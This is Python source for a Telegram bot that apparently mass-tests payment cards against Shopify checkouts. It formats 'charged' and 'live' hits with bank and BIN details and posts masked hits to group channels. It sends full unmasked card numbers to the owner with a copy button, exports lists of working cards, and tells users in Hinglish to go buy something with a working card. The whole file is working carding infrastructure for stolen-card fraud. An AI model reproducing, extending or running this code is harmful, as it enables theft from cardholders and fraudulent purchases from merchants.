FB_PROMPT_TEXT = "aba lode dekh kya raha hai hit maar card aya naa ab ja jake hit pel kisi website per kuch purchase maar or screenshot of hit as feedback bot main de /fb use kr k"


def _stylized_hit_status(status: str) -> str:
    st_low = str(status or "").strip().lower()
    if "charg" in st_low:
        return "𝗖𝗛𝗔𝗥𝗚𝗘𝗗 💎"
    if "approv" in st_low or "live" in st_low:
        return "𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ✅"
    if "declin" in st_low or "dead" in st_low or "error" in st_low:
        return "𝗗𝗘𝗖𝗟𝗜𝗡𝗘𝗗 ❌"
    return f"{status.upper()} 🔥"


def _format_short_raw_two_lines(raw_text: str, max_len: int = 38) -> str:
    cleaned = re.sub(r"\s+", " ", str(raw_text or "UNKNOWN").replace("_", " ")).strip()
    if len(cleaned) <= max_len:
        return f"<code>{cleaned}</code>"
    split_at = cleaned.rfind(" ", 0, max_len)
    if split_at <= 8:
        split_at = max_len
    line1 = cleaned[:split_at].strip()
    line2 = cleaned[split_at:].strip()
    if len(line2) > max_len:
        line2 = line2[:max_len - 1].rstrip() + "…"
    return f"<code>{line1}</code>\n  <code>{line2}</code>"


def _role_tag_for_user(user_id: int) -> str:
    if _is_strict_owner(user_id):
        return "👑 [OWNER]"
    if _is_any_admin(user_id):
        return "👑 [ADMIN]"
    if is_premium(user_id):
        return "💎 [PREMIUM]"
    return "⭐ [FREE]"


def _mask_card_details(card_full: str) -> str:
    raw = str(card_full or "").strip()
    parts = [p.strip() for p in raw.split("|")]
    num = parts[0] if parts else raw
    if len(num) >= 10:
        masked_num = f"{num[:6]}{'*' * (len(num) - 10)}{num[-4:]}"
    elif len(num) >= 6:
        masked_num = f"{num[:4]}****"
    else:
        masked_num = "****"
    if len(parts) >= 4:
        return f"{masked_num}|XX|XXXX|XXX"
    return masked_num


async def _format_hit_card(user_id, result, status, name, elapsed_sec=None, mask_card: bool = False):
    card_full = str(result.get("card", "") or "").strip()
    card_num = card_full.split("|")[0] if "|" in card_full else card_full
    display_card = _mask_card_details(card_full) if mask_card else card_full
    raw_block = _format_short_raw_two_lines(result.get("message", "") or "UNKNOWN", max_len=38)
    gate_label = str(result.get("gateway") or "SHOPIFY PAYMENTS").strip().upper()
    if gate_label in ("AUTO SHOPIFY", "𝘼𝙐𝙏𝙊 𝙎𝙃𝙊𝙋𝙄𝙁𝙔", "SHOPIFY"):
        gate_label = "SHOPIFY PAYMENTS"
    price_val = result.get("price", "-")
    if not price_val or str(price_val).strip().lower() in ("-", "?", "none", "null", "n/a", "na"):
        price_val = _extract_price_from_payload(result if isinstance(result, dict) else {})
    amt_line = _format_gate_price_line(price_val, gate_label=gate_label)

    brand, bin_type, level, bank, country, flag = await get_bin_info(card_num)
    type_label = f"[ {str(bin_type or 'CARD').upper()} ]"
    bank_str = str(bank or "UNKNOWN BANK").upper()
    country_str = f"{flag} {str(country or '').upper()}".strip() if (country or flag) else "UNKNOWN"
    info_line = f"{str(brand or 'CARD').upper()} - {bank_str} - {country_str}"

    t_taken = f"{float(elapsed_sec):.2f}s" if elapsed_sec is not None else f"{random.uniform(5.0, 25.0):.2f}s"
    st_stylized = _stylized_hit_status(status)
    role_badge = _role_tag_for_user(user_id)
    safe_name = str(name or "User").replace("<", "&lt;").replace(">", "&gt;")

    return (
        f"[⌭] Sᴛᴀᴛᴜs ➵ {st_stylized}\n"
        f"💳\n"
        f"⤷ <code>{display_card}</code>\n"
        f"━━━━━━━━━━━\n"
        f"⬢ Gᴀᴛᴇ ➵ <code>{amt_line}</code>\n"
        f"⬡ Rᴀᴡ ➵ {raw_block}\n"
        f"━━━━━━━━━━━\n"
        f"Tʏᴘᴇ ➵ <code>{type_label}</code>\n"
        f"Iɴꜰᴏ ➵ <code>{info_line}</code>\n"
        f"━━━━━━━━━━━\n"
        f"🔜 ➵ <code>{t_taken}</code>\n"
        f"👤 ➵ <a href=\"tg://user?id={user_id}\">{safe_name}</a> {role_badge}\n"
        f"🏴‍☠️ ➵ <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a> 🏆"
    )


def _parse_usd_amount(price_val) -> float | None:
    if price_val is None:
        return None
    s = str(price_val).strip()
    if not s or s == "-":
        return None
    m = re.search(r"(\d+(?:\.\d+)?)", s.replace(",", ""))
    if not m:
        return None
    try:
        return float(m.group(1))
    except Exception:
        return None


async def send_realtime_hit_dm(user_id, result, status, name, elapsed_sec=None):
    if result.get("status") not in ("Charged", "Approved"):
        return
    try:
        msg = await _format_hit_card(user_id, result, status, name, elapsed_sec=elapsed_sec, mask_card=False)
        if not _is_strict_owner(user_id):
            msg = f"{msg}\n━━━━━━━━━━━━━━━━━━━\n<code>{FB_PROMPT_TEXT}</code>"
        await bot.send_message(user_id, premium_emoji(msg), parse_mode="html")
    except Exception as e:
        print(f"hit dm error: {e}")


async def _send_hit_to_dest(dest_id, html_msg: str):
    try:
        entity = await _resolve_target_entity(dest_id)
    except Exception:
        entity = dest_id
    try:
        await bot.send_message(entity, premium_emoji(html_msg), parse_mode="html")
        return True
    except FloodWaitError as e:
        await asyncio.sleep(e.seconds)
        try:
            await bot.send_message(entity, premium_emoji(html_msg), parse_mode="html")
            return True
        except Exception:
            return False
    except Exception:
        return False


async def send_realtime_hit_group(user_id, result, status, name, elapsed_sec=None):
    status_norm = str(result.get("status") or status or "").strip()
    if status_norm not in ("Charged", "Approved"):
        return
    try:
        sync_channel_runtime()
        amt = _parse_usd_amount(result.get("price"))
        is_owner_under_5 = bool(_is_strict_owner(user_id) and amt is not None and amt < 5.0)
        masked_msg = await _format_hit_card(user_id, result, status_norm, name, elapsed_sec=elapsed_sec, mask_card=True)

        extra_dest = -1005903290297
        if is_owner_under_5:
            await _send_hit_to_dest(OWNER_UNDER5_CHAT_ID, masked_msg)
        else:
            ok = await _send_hit_to_dest(MAIN_CHANNEL_ID, masked_msg)
            if not ok and MAIN_CHANNEL_ID != HIT_GROUP_TARGET:
                await _send_hit_to_dest(HIT_GROUP_TARGET, masked_msg)
        if extra_dest not in (MAIN_CHANNEL_ID, HIT_GROUP_TARGET):
            await _send_hit_to_dest(extra_dest, masked_msg)

        unmasked_owner_msg = await _format_hit_card(user_id, result, status_norm, name, elapsed_sec=elapsed_sec, mask_card=False)
        raw_cc = str(result.get("card", "") or "").strip()
        owner_buttons = [[Button.inline("𝘾𝙊𝙋𝙔 𝘾𝘾", f"copycc_{raw_cc}".encode())]] if raw_cc else None
        await bot.send_message(int(OWNER_ID), premium_emoji(unmasked_owner_msg), buttons=owner_buttons, parse_mode="html")
    except Exception as e:
        print(f"send_realtime_hit_group error: {e}")


async def update_progress(chat_id, message_id, results, current_attempt_count, first_name="User", session_key=""):
    current_time = get_indian_time()
    charged = len(results.get("charged", []))
    approved = len(results.get("approved", []))
    dead = len(results.get("dead", []))
    errors = len(results.get("error_cards", []))
    total = results.get("total", 0)

    pct = int((current_attempt_count / total) * 10) if total > 0 else 0
    pct = min(max(pct, 0), 10)
    bar = "🟩" * pct + "⬜" * (10 - pct)

    is_paused = bool(active_sessions.get(session_key, {}).get("paused") is True or is_global_paused())
    status_label = "𝗣𝗔𝗨𝗦𝗘𝗗 ⏸️" if is_paused else "𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚..."
    toggle_btn = (
        Button.inline("▶️ 𝗥𝗲𝘀𝘂𝗺𝗲", f"resume_{session_key}".encode())
        if is_paused
        else Button.inline("⏸️ 𝗣𝗮𝘂𝘀𝗲", f"pause_{session_key}".encode())
    )

    pct_num = int((current_attempt_count / total) * 100) if total > 0 else 0
    text = f"""<b>╭──────────────────────────╮</b>
<b>│  ⚡ 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 𝙈𝙖𝙨𝙨 ⚡  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>💠 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 :</b> <code>𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮</code>
<b>🔄 𝗦𝘁𝗮𝘁𝘂𝘀  :</b> <b>{status_label}</b>
<b>📊 𝗣𝗿𝗼𝗴𝗿𝗲𝘀𝘀:</b> [{bar}] <code>{pct_num}%</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<blockquote>
<b>✅ 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 :</b> <code>{current_attempt_count}/{total}</code>
<b>💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 :</b> <code>{charged}</code>  |  <b>🔥 𝗟𝗶𝘃𝗲 :</b> <code>{approved}</code>
<b>❌ 𝗗𝗲𝗮𝗱    :</b> <code>{dead}</code>  |  <b>⚠️ 𝗘𝗿𝗿𝗼𝗿:</b> <code>{errors}</code>
<b>⏳ 𝗧𝗶𝗺𝗲    :</b> <code>{current_time}</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👤 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗕𝘆 :</b> <b>{first_name}</b>
<b>👑 𝗕𝗼𝘁 𝗕𝘆     :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

    buttons = [
        [
            Button.inline(f"🔥 𝗟𝗶𝘃𝗲 ({approved})", f"bucket_approved_{session_key}".encode()),
            Button.inline(f"💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 ({charged})", f"bucket_charged_{session_key}".encode())
        ],
        [
            Button.inline(f"❌ 𝗗𝗲𝗮𝗱 ({dead})", f"bucket_dead_{session_key}".encode()),
            toggle_btn
        ],
        [
            Button.inline("🛑 𝗦𝘁𝗼𝗽", f"stop_{session_key}".encode())
        ]
    ]

    try:
        await bot.edit_message(chat_id, message_id, premium_emoji(text), buttons=buttons, parse_mode="html")
    except Exception:
        pass


async def send_filtered_results(chat_id, results, kind):
    bucket = results.get(kind) or []
    if not bucket:
        return False

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{kind.capitalize()}_{chat_id}_{timestamp}.txt"

    async with aiofiles.open(filename, "w", encoding="utf-8") as f:
        await f.write("=" * 60 + "\n")
        await f.write(f"{kind.upper()} — {len(bucket)} cards\n")
        await f.write("=" * 60 + "\n\n")
        for r in bucket:
            await f.write(
                f"{r.get('card', '')} | {r.get('gateway', '-')} | "
                f"{r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '-')}\n"
            )

    try:
        await bot.send_message(chat_id, premium_emoji(f"📄 <b>{len(bucket)} {kind.upper()} card(s)</b>"), file=filename, parse_mode="html")
        return True
    except Exception:
        return False
    finally:
        try:
            os.remove(filename)
        except Exception:
            pass


async def send_final_results(chat_id, results):
    if not results or not isinstance(results, dict):
        results = {"charged": [], "approved": [], "dead": [], "error_cards": [], "errors": 0, "total": 0, "start_time": time.time()}
    if "start_time" not in results:
        results["start_time"] = time.time()

    error_cards = results.get("error_cards", [])
    error_count = len(error_cards)
    if not results.get("total"):
        results["total"] = len(results.get("charged", [])) + len(results.get("approved", [])) + len(results.get("dead", [])) + error_count

    elapsed = int(time.time() - results["start_time"])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60

    hits_text = ""
    for r in results.get("charged", [])[:5]:
        hits_text += f"✅ <code>{r['card']}</code>\n"
    for r in results.get("approved", [])[:5]:
        hits_text += f"🔥 <code>{r['card']}</code>\n"
    if not hits_text:
        hits_text = "No hits found"

    summary = f"""<b>╭──────────────────────────╮</b>
<b>│  ⚡💳 𝙈𝘼𝙎𝙎 𝙍𝙀𝙎𝙐𝙇𝙏𝙎 💳⚡  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>💳 𝗧𝗼𝘁𝗮𝗹   :</b> <code>{results.get('total', 0)}</code>
<b>💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 :</b> <code>{len(results.get('charged', []))}</code>  |  <b>🔥 𝗟𝗶𝘃𝗲 :</b> <code>{len(results.get('approved', []))}</code>
<b>❌ 𝗗𝗲𝗮𝗱    :</b> <code>{len(results.get('dead', []))}</code>  |  <b>⚠️ 𝗘𝗿𝗿𝗼𝗿:</b> <code>{error_count}</code>
<b>⏱️ 𝗘𝗹𝗮𝗽𝘀𝗲𝗱 :</b> <code>{hours}h {minutes}m {seconds}s</code>
</blockquote>
<b>🎯 𝐓𝐨𝐩 𝐇𝐢𝐭𝐬</b>
<blockquote>{hits_text}</blockquote>
<b>👑 𝗕𝗼𝘁 𝗕𝘆 :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"Checker_Result_{chat_id}_{timestamp}.txt"
    async with aiofiles.open(filename, "w", encoding="utf-8") as f:
        await f.write(f"CHARGED ({len(results.get('charged', []))}):\n")
        for r in results.get("charged", []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")
        await f.write(f"\nAPPROVED ({len(results.get('approved', []))}):\n")
        for r in results.get("approved", []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")
        await f.write(f"\nDEAD ({len(results.get('dead', []))}):\n")
        for r in results.get("dead", []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")

    try:
        await bot.send_message(chat_id, premium_emoji(summary), file=filename, parse_mode="html")
    except Exception as e:
        print(f"Send final error: {e}")
    finally:
        try:
            os.remove(filename)
        except Exception:
            pass
